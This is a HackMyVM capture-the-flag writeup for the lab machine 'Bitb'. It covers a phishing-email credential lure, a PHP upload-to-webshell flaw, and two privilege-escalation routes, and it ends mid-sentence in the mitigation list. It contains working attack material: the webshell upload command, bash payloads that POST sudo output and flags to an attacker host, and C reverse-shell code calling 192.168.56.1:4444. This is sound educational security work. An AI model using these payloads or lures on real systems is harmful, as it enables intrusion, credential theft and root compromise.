---
layout: page
title: "Bitb - HackMyVM Writeup"
subtitle: "Complete walkthrough of an SMTP BITB credential-harvesting lure, Artifactory PUT upload RCE, embedded abidle credentials, and two independent root routes through a staged engine and a /proc namespace crossing"
permalink: /ctf/writeups/hackmyvm/bitb/
platform: hackmyvm
machine_name: "Bitb"
difficulty: Hard
os: Linux
---

## Machine Information

<div class="hmv-info-card">
  <div class="hmv-card-header">
    <div class="htb-header-left">
      <img src="{{ page.avatar_url | default: ('/assets/images/machines/' | append: page.machine_name | downcase | replace: ' ', '-' | replace: '_', '-' | append: '.png') | relative_url }}" alt="Bitb" class="hmv-avatar-glow" onerror="this.src='{{ '/assets/images/logo.png' | relative_url }}';" />
      <div>
        <h3 class="hmv-machine-title">Bitb</h3>
        <span style="font-size: 0.85rem; color: var(--text-secondary);">Linux</span>
      </div>
    </div>
    <span class="hmv-diff-badge hard">HARD</span>
  </div>

  <div class="hmv-meta-row" style="grid-template-columns: repeat(4, 1fr);">
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Platform</span>
      <span class="hmv-meta-val orange">HackMyVM</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">OS</span>
      <span class="hmv-meta-val">Linux</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Difficulty</span>
      <span class="hmv-meta-val">Hard</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">IP Address</span>
      <span class="hmv-meta-val" style="font-family: monospace; font-size: 0.95rem;">DHCP</span>
    </div>
  </div>
</div>

## Attack Path Overview

```mermaid
flowchart TD
    A["Recon: SMTP 25, Apache 80; vhosts bitb.hmv and login.bitb.hmv"] --> B["Send an IT-support SMTP lure to luke.alike@bitb.hmv with a callback URL"]
    B --> C["bitb-bot polls the Maildir, fetches the landing page, validates BitB hooks and POSTs credentials"]
    C --> D["Log in to Artifactory; download bitb.elf and extract abidle's password"]
    D --> E["Authenticated Artifactory PUT uploads a PHP webshell and a PTY su helper"]
    E --> F["www-data command execution, then su to abidle inside Apache's hardened mount namespace"]
    F --> G["Apache namespace shows a masked /etc/sudoers, so sudo fails there"]
    G --> H["Route A: replace the staged engine; albeidle-worker executes the callback as abidle"]
    H --> I["Worker namespace has real sudoers and a full sudo grant: root and both flags; restore engine"]
    G --> J["Route B: overwrite the worker script through /proc/worker/root"]
    J --> K["Kill the worker; systemd restarts the modified script in the real namespace"]
    K --> L["Real sudoers yields root and both flags; restore worker, remove proof, clean restart"]
```

> [!NOTE]
> Bitb is a Hard HackMyVM machine by `eMVee`, released on 17/09/2026. It has
> two submission tiers: user and root. Both succeed from the same `abidle`
> code-execution primitive inside Apache's hardened namespace, but the root
> delivery is independently validated through two different trust boundaries:
> the Artifactory staged-engine pipeline (Route A) and a cross-namespace write
> through `/proc/<worker_pid>/root` (Route B). Evidence is retained as text and
> command transcripts under the machine folder; the repository's screenshot
> directory is empty, so this writeup is text-based.

---

## Phase 1: Reconnaissance & Enumeration

### 1. Target and Port Discovery

The target was reachable at `192.168.56.105` over the VirtualBox host-only
network, with the attack host at `192.168.56.1`:

| Field | Value |
|-------|-------|
| IP address | `192.168.56.105` (DHCP) |
| Hostname | `bitb` |
| Virtual machine | `Bitb-HMV` |
| Host OS | Ubuntu 26.04 (amd64) |
| Kernel | `7.0.0-30-generic` |
| Web server | Apache/2.4.66 (Ubuntu) with PHP |
| Mail server | Postfix on TCP/25 |

A Python TCP-connect sweep of all 65,535 ports completed in 51.5 seconds and
returned two open ports:

```text
RESULT_OPEN=[25, 80] elapsed=51.5s
```

The scan progress is in `nmap/tcp-connect-scan.txt`; the service identification
came from the HTTP `Server` header, the SMTP exchange, and host logs reviewed
later through the web shell.

| Port | Protocol | Service | Evidence |
|------|----------|---------|----------|
| 25 | TCP | SMTP / Postfix | Unauthenticated mail submission; local delivery logs identify Postfix and the Luke-to-lalike alias |
| 80 | TCP | Apache/2.4.66 (Ubuntu) / PHP | `Server: Apache/2.4.66 (Ubuntu)` and PHP application responses |

### 2. Virtual Hosts and Contact Surface

Host-header enumeration and path checks identified the main marketing site
`http://bitb.hmv/` and the gateway virtual host `login.bitb.hmv`:

```text
baseline host=bitb.hmv path=/ status=200 len=4648
login.bitb.hmv status=200 len=5967
```

The main page presents "Bored In The Business" and a contact section that says:

> Ready to deploy the BITB revenue engine across your corporate storage
> environments? ... To get started, simply send us an email providing the
> details of where we should log on.

The contact address is `luke.alike@bitb.hmv`, and the main page links its
"Portal Login" button to `http://login.bitb.hmv`. The gateway login form posts
`username` and `password`
back to the same vhost. Source reviewed after initial code execution showed that
the login handler deliberately delays invalid responses by 1.5 to 3.5 seconds
and randomizes between HTTP 200, 401, and 403, so credential brute force is not
the intended path.

The Artifactory login view at `/artifactory/` returned a 1,688-byte login page
with the same corporate email and password fields. The marketing page's request
to send an email to Luke, combined with open SMTP, is the intended entry point.

---

## Phase 2: Foothold - SMTP BitB Credential Lure

### 1. Delivering the Lure

Port 25 accepted unauthenticated mail from an arbitrary local-domain sender. An
HTML message was sent from `it-support@bitb.hmv` to `luke.alike@bitb.hmv`,
claiming that Luke's BITB enterprise workspace session had expired and linking
to the callback server:

```html
<p>Dear Luke,</p>
<p>Our infrastructure team detected an expired session on your BITB enterprise
workspace. Please re-authenticate through the secure gateway below to restore
automated deployment access:</p>
<p><a href="http://192.168.56.1:8080/">http://192.168.56.1:8080/</a></p>
<p>Regards,<br>BITB IT Support</p>
```

The retained raw message is `loot/solver_run/sent_email.eml` (672 bytes,
SHA-256 `b77f24fbe6b4edb5648b2161f2533c114ec89f04bedf832f10e8e992647f9caa`).
SMTP delivery did not need credentials. Postfix accepted the message and
delivered it locally using `orig_to=<luke.alike@bitb.hmv>` to
`to=<lalike@bitb.hmv>`, where the mailbox scanner reads mail.

### 2. The bitb-bot Automation

Later filesystem review found `bitb-bot.service` running as `lalike`:

```ini
[Service]
Type=simple
User=lalike
Group=lalike
WorkingDirectory=/home/lalike
ExecStart=/bin/bash /home/lalike/.bot/.bot_user.sh
Restart=always
RestartSec=5
```

The script polls `/home/lalike/Maildir/new` every five seconds. For each new
message it extracts the first HTTP URL whose host is an IPv4 literal, downloads
the page with `curl`, and validates that the raw HTML contains one of the
challenge's BitB markers:

```bash
FULL_TARGET_URL=$(grep -oE "http://[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+(:[0-9]+)?/" "${EMAIL_FILE}" | head -n 1 | tr -d '\r' | tr -d ' ')
curl -s -m 5 "${FULL_TARGET_URL}" > /tmp/bitb_target_page.html
VALID_BITB=$(grep -E 'data-server-url|stealCredentials|bitbWindow' /tmp/bitb_target_page.html)
DYNAMIC_SERVER_URL=$(grep -oE 'data-server-url="[^"]+"' /tmp/bitb_target_page.html | cut -d'"' -f2 | head -n 1 | tr -d '\r')
```

If the marker check passes, the script treats the challenge as a real BitB
setup, parses `data-server-url`, and POSTs a JSON credential object to
`<data-server-url>/log`. In this simulation the bot does not launch a browser:
its user agent is `curl/8.18.0`, and its "captured" login values are hardcoded
in the bot script:

```json
{
  "username": "luke.alike@bitb.hmv",
  "password": "BrowserInTheBrowserAttack",
  "timestamp": "2026-12-18T21:35:15Z"
}
```

The landing page used by the solver is embedded in the solver and retained as
`exploits/bitb/landing.html` (6,525 bytes, SHA-256
`15e55647ab694e16843db5f7e690261fce2363c990a4db3adb2ba1e302b8d35f`). It
imitates a browser window and exposes the three markers the bot checks,
including `<div id="bitbWindow" ... data-server-url="...">` and a
`stealCredentials()` function.

The first successful solver callback sequence in
`loot/solver_run/callbacks.jsonl` was:

| Time (UTC) | Request | Result |
|------------|---------|--------|
| 21:35:17 | Solver sends SMTP message | `sent_email.eml` recorded |
| 21:35:18 | `GET /` from `192.168.56.105` | Landing page fetched with `curl/8.18.0` |
| 21:35:21 | `POST /log` from `192.168.56.105` | 121-byte JSON credential object captured |

This yielded valid Artifactory credentials for Luke:
`luke.alike@bitb.hmv:BrowserInTheBrowserAttack`. An earlier manual run at
20:37 produced the same sequence in `loot/callbacks.jsonl`.

---

## Phase 3: Artifactory Access, Embedded Credential & Namespace Barrier

### 1. Authenticated Dashboard and bitb.elf

Posting Luke's credentials to `/artifactory/index.php` created an authenticated
PHP session redirecting to the dashboard. The dashboard advertised the upload
path and listed two staged artifacts:

| Artifact | Size | Staged by | Initial download record |
|----------|------|-----------|-------------------------|
| `bitb.elf` | 15.95 KB (16,328 bytes) | `luke.alike@bitb.hmv` | `external operator` |
| `bored_business_yield_engine.elf` | 15.59 KB (15,960 bytes) | `luke.alike@bitb.hmv` | `al.be.idle@bitb.hmv` |

The dashboard's instruction box gave the upload URI pattern:

```text
http://bitb.hmv/artifactory/libs-release-local/[filename].elf
```

Downloading `/artifactory/libs-release-local/bitb.elf` required no artifact
authentication once the URL was known. The retained file is
`loot/solver_run/bitb.elf` (16,328 bytes, SHA-256
`b8f078b3b406182358d877f3427b646707c2a879d21e02ddaa70fb7325d77936`). Running
`strings` over it showed the embedded infrastructure-management credentials:

```text
abidle
9ToFive_Surfer
Bored In The Business
=== BITB Infrastructure Management Login ===
```

The password `9ToFive_Surfer` unlocks the local `abidle` account, whose group
memberships are:

```text
uid=1000(abidle) gid=1000(abidle)
groups=1000(abidle),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),100(users),101(lxd)
```

The `lxd` group was a dead end: `/usr/sbin/lxc` and `/usr/sbin/lxd` existed,
but the daemon was inactive and the expected snap paths and Unix socket were
absent. The interesting group was
`sudo`, but the real sudoers file is hidden inside Apache's mount namespace.

### 2. Artifactory PUT-to-Webshell Vulnerability

Filesystem and source review obtained the application's `.htaccess` and
`index.php`. The `.htaccess` disables Apache's normal method restrictions for
the directory and rewrites artifact requests into the PHP front controller:

```apache
<LimitExcept GET POST OPTIONS>
    Require all granted
</LimitExcept>

RewriteEngine On
RewriteBase /artifactory/

RewriteRule ^libs-release-local/(.*)$ index.php [QSA,L]
```

The PUT/POST branch in `/var/www/html/artifactory/index.php` checks for a
`/libs-release-local/` URI, verifies Basic authentication (only the password
`BrowserInTheBrowserAttack` is compared), derives the destination from
`basename($_SERVER['REQUEST_URI'])`, and streams `php://input` straight into the
repository directory:

```php
if ($_SERVER['REQUEST_METHOD'] === 'PUT' || $_SERVER['REQUEST_METHOD'] === 'POST') {
    if (strpos($_SERVER['REQUEST_URI'], '/libs-release-local/') !== false) {
        if (!isset($_SERVER['PHP_AUTH_USER']) || $_SERVER['PHP_AUTH_PW'] !== 'BrowserInTheBrowserAttack') {
            header('HTTP/1.0 401 Unauthorized');
            exit;
        }
        $filename = basename($_SERVER['REQUEST_URI']);
        $target_path = $repo_dir . $filename;
        $input = fopen("php://input", "r");
        $file = fopen($target_path, "w");
        stream_copy_to_stream($input, $file);
        fclose($input); fclose($file);
        header('HTTP/1.1 201 Created');
        echo json_encode(["status" => "success", "repo" => "libs-release-local", "file" => $filename, "user" => $_SERVER['PHP_AUTH_USER']]);
        exit;
    }
}
```

The repository directory is `/var/www/html/artifactory/repository-storage/`,
which is directly web-accessible under `/artifactory/repository-storage/`.
There is no extension allowlist, content check, or separation between uploaded
artifacts and executable web content, so any authenticated PUT can plant a PHP
web shell.

A PHP diagnostic shell was uploaded and returned HTTP 201:

```bash
curl -sS -u 'luke.alike@bitb.hmv:BrowserInTheBrowserAttack' \
  -X PUT --data-binary @sync_diag.php \
  http://192.168.56.105/artifactory/libs-release-local/sync_diag_9c1f.php
```

```json
{"status":"success","repo":"libs-release-local","file":"sync_diag_9c1f.php","user":"luke.alike@bitb.hmv"}
```

Requesting `http://192.168.56.105/artifactory/repository-storage/sync_diag_9c1f.php?cmd=id`
executed as `www-data` (`uid=33(www-data) gid=33(www-data)`). The solver uses
the same primitive with `vq_bitb_ws.php` for command execution and uploads
`vq_bitb_su.py`, a small PTY helper that runs `su` and supplies the password
when it sees the `Password:` prompt:

```python
pid, fd = pty.fork()
if pid == 0:
    os.execvp("su", ["su", "-c", command, user])
# collect output until b"Password:" appears, then write password + "\n"
```

Invoking the helper through the web shell with `abidle` and `9ToFive_Surfer`
returned `uid=1000(abidle)` and the group list above. This is code execution as
`abidle`, but still inside the Apache service's mount namespace.

### 3. The Apache Mount-Namespace Barrier

The Apache service unit and systemd settings apply substantial hardening. The relevant effective settings were:

```ini
ProtectSystem=full
ProtectHome=read-only
InaccessiblePaths=/boot /root -/etc/sudoers -/etc/sudoers.d -/etc/ssh -/etc/apt
ProtectProc=invisible
ProcSubset=pid
PrivateTmp=true
RestrictNamespaces=yes
MemoryDenyWriteExecute=yes
```

In Apache's namespace the result was unambiguous:

```text
uid=1000(abidle) ... groups=1000(abidle),4(adm),24(cdrom),27(sudo),...
sudo: Sorry, user abidle may not run sudo on bitb.
---------- 1 root root 0 Dec 18 20:19 /etc/sudoers
ls: cannot open directory '/etc/sudoers.d': Permission denied
```

`/proc/self/mountinfo` showed `/etc` and `/home` mounted read-only and
`/etc/sudoers` replaced by a systemd inaccessible placeholder
(`/systemd/inaccessible/reg`). The Apache namespace was
`mnt:[4026532251]`.

The worker service, however, runs in the real namespace `mnt:[4026531832]`.
Because it runs as the same user, `abidle`, its `/proc` entry is visible despite
`ProtectProc=invisible` (that option hides other UIDs, not the same UID), and
no Yama ptrace restriction was present. From the Apache-namespace `abidle`
shell, the worker's root filesystem was readable through `/proc`:

```text
-r--r----- 1 root   root   1800 Jan 21  2026 /proc/1360/root/etc/sudoers
-rwxrwxr-x 1 abidle abidle 2252 Aug 30 12:52 /proc/1360/root/home/abidle/.task/download_worker.sh
```

That `/proc/<worker_pid>/root` view exposed both the real sudoers policy and a
writeable worker script, leading to two independent ways to execute code in the
worker's namespace as `abidle`, where `sudo` grants full root access.

---

## Phase 4: Route A - Staged Engine Execution via albeidle-worker

### 1. The Worker Pipeline

`albeidle-worker.service` runs as `abidle` and is configured to restart
forever after a five-second delay:

```ini
[Service]
Type=simple
User=abidle
Group=abidle
WorkingDirectory=/home/abidle
ExecStart=/bin/bash /home/abidle/.task/download_worker.sh
Restart=always
RestartSec=5
```

The original worker script is
`/home/abidle/.task/download_worker.sh`, 2,252 bytes, mode `775`
`abidle:abidle`, SHA-256
`b25fd61e8dbd16dc29db523c070b689eb94ff8684ad45fb22c5b850dbb7756ef`.
Its loop checks for the staged engine in the repository directory:

```bash
REPO_URL="http://localhost/artifactory/libs-release-local"
DOWNLOAD_DIR="/home/abidle/.task/downloads"
TARGET_FILE="bored_business_yield_engine.elf"
mkdir -p "$DOWNLOAD_DIR"

while true; do
    if [ -f "/var/www/html/artifactory/repository-storage/$TARGET_FILE" ]; then
        curl -s -A "AlbertBot" "$REPO_URL/$TARGET_FILE" > "$DOWNLOAD_DIR/$TARGET_FILE"
        if [ -s "$DOWNLOAD_DIR/$TARGET_FILE" ]; then
            chmod +x "$DOWNLOAD_DIR/$TARGET_FILE"
            echo "[!] Executing $TARGET_FILE under abidle privilege context..."
            "$DOWNLOAD_DIR/$TARGET_FILE" &
            sleep 2
        else
            echo "[!] Error: Failed to download the file via HTTP pipeline."
        fi
        rm -f "$DOWNLOAD_DIR/$TARGET_FILE"
    else
        echo "[*] Albert scanning repository... Target file $TARGET_FILE not staged yet."
    fi
    sleep 300
done
```

The original engine is 15,960 bytes, SHA-256
`44b554fc59beedc063bab3e7e59f2aaf801922023703b9b0bd9d181e5d4e3986`.
The worker does not verify its signature or compare its hash; it only checks
that the file exists, is nonempty, and executable. Any authenticated Artifactory
PUT to `libs-release-local/bored_business_yield_engine.elf` therefore becomes a
payload execution in the worker's mount namespace as `abidle`.

### 2. Callback Payload and Proof

The solver first downloads the original engine and saves it as
`loot/solver_run/engine_original.elf`. It then replaces the engine with a bash
script that gathers identity, namespace, cgroup, sudoers, `sudo -l`, and flag
output, POSTs the result to the callback server, and removes its temporary
output file:

```bash
#!/bin/bash
OUT=$(mktemp)
{
  echo "===VQ route A staged-artifact execution==="
  date -u
  echo "pid=$$"
  id
  echo "mnt_ns=$(readlink /proc/self/ns/mnt)"
  echo "cgroup=$(cat /proc/self/cgroup)"
  echo "---sudoers---"
  ls -l /etc/sudoers /etc/sudoers.d 2>&1
  echo "---sudo -l---"
  printf '%s\n' 9ToFive_Surfer | sudo -S -p '' -l 2>&1
  echo "---root---"
  printf '%s\n' 9ToFive_Surfer | sudo -S -p '' sh -c 'id; echo ===ROOTFLAG===; grep -aoE "HMV\{[^}]+\}" /root/root.txt; echo ===USERFLAG===; grep -aoE "HMV\{[^}]+\}" /home/lalike/user.txt' 2>&1
  echo "===VQ route A done==="
} > "$OUT" 2>&1
curl -sS -m 10 -X POST --data-binary @"$OUT" http://192.168.56.1:8080/route-a >/dev/null 2>&1
rm -f "$OUT"
```

The payload was uploaded with the authenticated PUT endpoint, and the then
worker PID `3416` was killed so that systemd restarted the worker immediately
instead of waiting out the 300-second sleep. The restarted worker (`5403`) found
the staged engine, downloaded it, and executed it in the worker namespace. The
callback body is retained as `loot/solver_run/route_a_proof.txt` (704 bytes,
SHA-256 `cbf51c1e65261362c79f35f5d8aae62f2eabdc92944452f0b36480cebed6d5bb`):

```text
===VQ route A staged-artifact execution===
Fri Dec 18 09:35:22 PM UTC 2026
pid=5407
uid=1000(abidle) gid=1000(abidle) groups=1000(abidle),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),100(users),101(lxd)
mnt_ns=mnt:[4026531832]
cgroup=0::/system.slice/albeidle-worker.service
---sudoers---
-r--r----- 1 root root 1800 Jan 21  2026 /etc/sudoers

/etc/sudoers.d:
total 4
-r--r----- 1 root root 863 Jan 14  2026 README
---sudo -l---

User abidle may run the following commands on bitb:
    (ALL : ALL) ALL
---root---
uid=0(root) gid=0(root) groups=0(root)
===ROOTFLAG===
HMV{You_h4c3d_BITB!_congratsz}
===USERFLAG===
HMV{I-used-a-bitb-attack-to-get-credentials}
===VQ route A done===
```

Note the namespace: `mnt:[4026531832]`, matching the worker rather than Apache.
In that namespace `/etc/sudoers` is the real 1,800-byte policy file, `sudo -l`
reports unconditional `(ALL : ALL) ALL`, and `sudo sh` returns `uid=0(root)`.
In the solver's `finally` block, the original engine was uploaded back with an
authenticated PUT and re-downloaded for SHA-256 verification against
`44b554fc59beedc063bab3e7e59f2aaf801922023703b9b0bd9d181e5d4e3986`.

### 3. Independently Validated ELF Reverse-Shell Payload

Before the automated callback solver, Route A was validated with a compiled
ELF payload rather than a shell script. `routeA_revshell.c` (755 bytes,
SHA-256 `8324a0c012264c5faabddba1acbfee0e57b4a25df95ee129adfcf5446aaa1f1f`)
connects back to `192.168.56.1:4444` and runs an interactive bash:

```c
struct sockaddr_in addr;
addr.sin_family = AF_INET;
addr.sin_port = htons(4444);
inet_pton(AF_INET, "192.168.56.1", &addr.sin_addr);
/* retry connect up to 15 times */
dup2(fd, 0); dup2(fd, 1); dup2(fd, 2);
char *argv[] = {"/bin/bash", "-i", NULL};
execv("/bin/bash", argv);
```

The 14,472-byte ELF (`routeA_revshell.elf`, SHA-256
`4bf8df7064840864bda11e92e6806d384ff5d5bed051fe5910bd69b2c88f5316`) was
uploaded in place of the staged engine and executed by the worker. A listener
captured the shell on TCP/4444; the manual session is retained in
`loot/artifactory/alt-route/routeA_revshell_session.txt` (926 bytes, SHA-256
`233dc799e6055e319fa86d93a87227a4221e06d2a229457ce07658c944a0f87b`). It
confirmed the same `abidle` identity, worker cgroup, `mnt:[4026531832]`, real
sudoers file, root group memberships, and both flags before exiting and
restoring the engine. This is the same root route with a different payload
form; the solver uses the HTTP callback script because it avoids an inbound
listener and gives deterministic output capture.

---

## Phase 5: Route B - `/proc/<worker_pid>/root` Namespace Crossing

### 1. Reaching the Real Worker Script

The second root route does not rely on the staged-engine pipeline at all. From
the Apache-namespace `abidle` shell, the worker's `/proc` entry can be located
and its root filesystem traversed:

```text
$ pgrep -u abidle -f download_worker
1360

$ ls -l /proc/1360/root/etc/sudoers /proc/1360/root/home/abidle/.task/download_worker.sh
-r--r----- 1 root   root   1800 Jan 21  2026 /proc/1360/root/etc/sudoers
-rwxrwxr-x 1 abidle abidle 2252 Aug 30 12:52 /proc/1360/root/home/abidle/.task/download_worker.sh
```

Although `/home` is read-only and `/etc/sudoers` is an empty 0-byte placeholder
inside Apache's mount namespace, `/proc/<worker_pid>/root` resolves paths in the
worker's mount namespace. The file is owned by `abidle` and writable (mode
`775`), and the process is visible because it belongs to the same UID. This
makes the worker script writable across the mount-namespace boundary. The
manual confirmation is in
`loot/artifactory/alt-route/ws-proc-ns-test.txt`; the solver path is
`/proc/<worker_pid>/root/home/abidle/.task/download_worker.sh`.

### 2. Replacing the Worker Script and Capturing Root

The solver reads the original worker bytes through `/proc/<worker_pid>/root`
(backing them up as `loot/solver_run/worker_original.sh`), writes a temporary
file next to the target through the same `/proc` path, `chmod`s it to `775`, and
atomically renames it over the worker script. It reads the path back to confirm
the replacement. The Route B payload is 748 bytes (SHA-256
`7e91d59ffcd191984aabdead78a21353005af4fc460ebd30a5c2d0aee5a9b830`):

```bash
#!/bin/bash
OUT=/home/abidle/.task/ns_proof.txt
{
  echo "===VQ route B /proc worker-script execution==="
  date -u
  echo "pid=$$"
  id
  echo "mnt_ns=$(readlink /proc/self/ns/mnt)"
  echo "cgroup=$(cat /proc/self/cgroup)"
  echo "---sudoers---"
  ls -l /etc/sudoers /etc/sudoers.d 2>&1
  echo "---sudo -l---"
  printf '%s\n' 9ToFive_Surfer | sudo -S -p '' -l 2>&1
  echo "---root---"
  printf '%s\n' 9ToFive_Surfer | sudo -S -p '' sh -c 'id; echo ===ROOTFLAG===; grep -aoE "HMV\{[^}]+\}" /root/root.txt; echo ===USERFLAG===; grep -aoE "HMV\{[^}]+\}" /home/lalike/user.txt' 2>&1
  echo "===VQ route B done==="
} > "$OUT" 2>&1
chmod 644 "$OUT"
curl -sS -m 10 -X POST --data-binary @"$OUT" http://192.168.56.1:8080/route-b >/dev/null 2>&1
sleep 300
```

The old worker PID `5403` was killed, and systemd started the modified script
as PID `5499`. Because systemd executes the script in the service's own mount
namespace, the payload saw the real `mnt:[4026531832]` and the real sudoers
policy. It wrote evidence to `/home/abidle/.task/ns_proof.txt`, POSTed it to the
callback server, and then slept to keep the service active while the solver
confirmed the proof. The callback body is retained as
`loot/solver_run/route_b_proof.txt` (708 bytes, SHA-256
`e4a7a1f72fe3650e9a691fbb6a80f35f4ec75563e6c079c3549faab987c022a2`):

```text
===VQ route B /proc worker-script execution===
Fri Dec 18 09:35:29 PM UTC 2026
pid=5499
uid=1000(abidle) gid=1000(abidle) groups=1000(abidle),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),100(users),101(lxd)
mnt_ns=mnt:[4026531832]
cgroup=0::/system.slice/albeidle-worker.service
---sudoers---
-r--r----- 1 root root 1800 Jan 21  2026 /etc/sudoers

/etc/sudoers.d:
total 4
-r--r----- 1 root root 863 Jan 14  2026 README
---sudo -l---

User abidle may run the following commands on bitb:
    (ALL : ALL) ALL
---root---
uid=0(root) gid=0(root) groups=0(root)
===ROOTFLAG===
HMV{You_h4c3d_BITB!_congratsz}
===USERFLAG===
HMV{I-used-a-bitb-attack-to-get-credentials}
===VQ route B done===
```

An earlier manual Route B run against PID `3342` produced the same result and
is retained as `loot/artifactory/alt-route/ws-routeB-proof.txt` (6,123 bytes,
SHA-256 `aabc0ec7b6c9b6876c022562c17deee8113395ca123379c797e10bf1429b15d3`);
that transcript includes the 4,304-byte ASCII-art `/root/root.txt`, from which
the `Root Flag:` line contains the same flag. The solver uses a `grep` for the
`HMV{...}` pattern so the proof is compact and deterministic.

### 3. Restoration and Cleanup

After the Route B proof was received, the solver restored the exact original
2,252-byte worker script through `/proc/<new_worker_pid>/root`, read it back to
verify equality with SHA-256
`b25fd61e8dbd16dc29db523c070b689eb94ff8684ad45fb22c5b850dbb7756ef`, deleted
`/home/abidle/.task/ns_proof.txt` via the same `/proc` path, and killed the
modified worker. Systemd restarted the original worker cleanly as PID `5629`;
the final readback of the script still matched the original bytes. The solver's
`finally` block also removed `vq_bitb_ws.php` and `vq_bitb_su.py` from the
webroot. During target cleanup, manually uploaded test files were removed and
their URLs confirmed to return the same 1,688-byte generic page as a
nonexistent path.

---

## Automated Exploitation

`tools/hmv_bitb_solver.py` is an IP-only end-to-end solver for the full chain
and both root routes. It uses only the Python standard library:

```text
Size:    36,952 bytes
Lines:   956
SHA-256: 0fcb3af47c37c0cc26f349ef7533620f2330371b86c1df620cc483ddb94301b1
```

```powershell
python tools\hmv_bitb_solver.py 192.168.56.105 --outdir loot\solver_run
```

Optional arguments are `--lhost` (auto-detected by default), `--http-port`
(default `8080`), `--routes` (comma-separated, default `a,b`), and `--outdir`
(default `loot/solver_run`). Exit code `0` means every selected route was solved
with flags extracted; `1` indicates setup or discovery failure, and `2`
indicates exploit failure.

The solver performs these stages:

1. Starts the callback HTTP server and sends the SMTP lure to
   `luke.alike@bitb.hmv`, waiting for the bot's `POST /log` credential callback.
2. Logs in to Artifactory, downloads `bitb.elf`, and extracts the `abidle`
   password. Uploads the PHP web shell and PTY `su` helper through the
   authenticated Artifactory PUT endpoint, then confirms `www-data` and
   `abidle` execution.
3. For Route A, backs up `bored_business_yield_engine.elf`, PUTs the callback
   payload in its place, kills the worker to force a fast systemd restart, waits
   for the `/route-a` proof, and restores the original engine with a SHA-256
   readback in a `finally` block.
4. For Route B, backs up the worker script through `/proc/<worker_pid>/root`,
   atomically replaces it via that path, kills the worker, waits for `/route-b`,
   restores the original worker, removes the proof file, kills the modified
   worker, and verifies the clean systemd restart. A best-effort restore path
   handles failures during replacement.
5. Saves the proof bodies, generated scripts, downloaded artifacts, callback
   log, raw email, and summary JSON, then shuts down the callback server and
   removes the uploaded web shell and helper.

The retained run started with the SMTP lure at `2026-12-18T21:35:17Z`; the
credential callback arrived at `21:35:21Z`, the Route A callback at `21:35:27Z`,
and the Route B callback at `21:35:33Z`. The summary in
`loot/solver_run/summary.json` (769 bytes, SHA-256
`366e7e90e1aaf19df540b80a9c87b1774147a48c8b21c6f0448b98dea16c6e09`) records:

```json
{
  "target": "192.168.56.105",
  "lhost": "192.168.56.1",
  "http_port": 8080,
  "routes_requested": ["a", "b"],
  "routes": {
    "a": {
      "route": "a",
      "old_worker_pid": 3416,
      "new_worker_pid": 5403,
      "user_flag": "HMV{I-used-a-bitb-attack-to-get-credentials}",
      "root_flag": "HMV{You_h4c3d_BITB!_congratsz}"
    },
    "b": {
      "route": "b",
      "old_worker_pid": 5403,
      "new_worker_pid": 5499,
      "clean_worker_pid": 5629,
      "user_flag": "HMV{I-used-a-bitb-attack-to-get-credentials}",
      "root_flag": "HMV{You_h4c3d_BITB!_congratsz}"
    }
  },
  "user_flag": "HMV{I-used-a-bitb-attack-to-get-credentials}",
  "root_flag": "HMV{You_h4c3d_BITB!_congratsz}",
  "error": null
}
```

Retained solver artifacts:

| Artifact | Size | SHA-256 |
|----------|------|---------|
| `loot/solver_run/bitb.elf` | 16,328 B | `b8f078b3b406182358d877f3427b646707c2a879d21e02ddaa70fb7325d77936` |
| `loot/solver_run/callbacks.jsonl` | 2,625 B | `25cb6fca6e63bfcb76ca2c5b9b886309a73b7e6cc1faf85b00d89e9115596e59` |
| `loot/solver_run/engine_original.elf` | 15,960 B | `44b554fc59beedc063bab3e7e59f2aaf801922023703b9b0bd9d181e5d4e3986` |
| `loot/solver_run/worker_original.sh` | 2,252 B | `b25fd61e8dbd16dc29db523c070b689eb94ff8684ad45fb22c5b850dbb7756ef` |
| `loot/solver_run/route_a_payload.sh` | 708 B | `7b3bd9670a0549f32fd8827fdb357f6b8143bc1fe22a48a42ba92af8d0445ae0` |
| `loot/solver_run/route_a_proof.txt` | 704 B | `cbf51c1e65261362c79f35f5d8aae62f2eabdc92944452f0b36480cebed6d5bb` |
| `loot/solver_run/route_b_worker.sh` | 748 B | `7e91d59ffcd191984aabdead78a21353005af4fc460ebd30a5c2d0aee5a9b830` |
| `loot/solver_run/route_b_proof.txt` | 708 B | `e4a7a1f72fe3650e9a691fbb6a80f35f4ec75563e6c079c3549faab987c022a2` |
| `loot/solver_run/sent_email.eml` | 672 B | `b77f24fbe6b4edb5648b2161f2533c114ec89f04bedf832f10e8e992647f9caa` |
| `loot/solver_run/summary.json` | 769 B | `366e7e90e1aaf19df540b80a9c87b1774147a48c8b21c6f0448b98dea16c6e09` |

The original worker, original engine, and both proof transcripts retain their
expected hashes after the run. The target's dynamic
`/var/www/html/artifactory/.download_history.json` was updated by normal
downloads recorded by the PHP application; the staging files and worker script
were restored to their original bytes.

---

## Flags

| Stage | Flag | Source evidence |
|-------|------|-----------------|
| User | `HMV{I-used-a-bitb-attack-to-get-credentials}` | `/home/lalike/user.txt`, captured in both `route_a_proof.txt` and `route_b_proof.txt` |
| Root | `HMV{You_h4c3d_BITB!_congratsz}` | ASCII-art `/root/root.txt`, extracted by both root-route payloads |

The root flag is embedded in a 4,304-byte ASCII-art file at `/root/root.txt`;
the `Root Flag:` line contains the `HMV{...}` value. User and root proofs were
reproduced independently in Route A and Route B.

---

## Key Takeaways & Mitigation

1. **SMTP spoofing plus an automated mailbox bot is a real credential-theft
   path.** The machine accepted unauthenticated local-domain mail, aliased
   Luke's address to `lalike`, and ran a bot that fetched any IPv4 URL found in
   an email and sent credentials to a page-controlled endpoint. Incoming mail
   should be authenticated, the bot should not submit credentials to arbitrary
   domains, and simulated browser workflows should validate the destination
   rather than trusting HTML marker strings.
2. **Artifact uploads must never execute from the web root.** The PHP endpoint
   checked only a password and wrote any filename and extension into an
   Apache-served directory. This turned a repository upload credential into
   direct `www-data` RCE. Artifact stores should live outside the document root,
   enforce extension and content checks, and separate "push" identity from
   interactive login credentials.
3. **Secrets embedded in downloadable artifacts are already compromised.**
   `bitb.elf` exposed `abidle:9ToFive_Surfer` through plain string analysis and
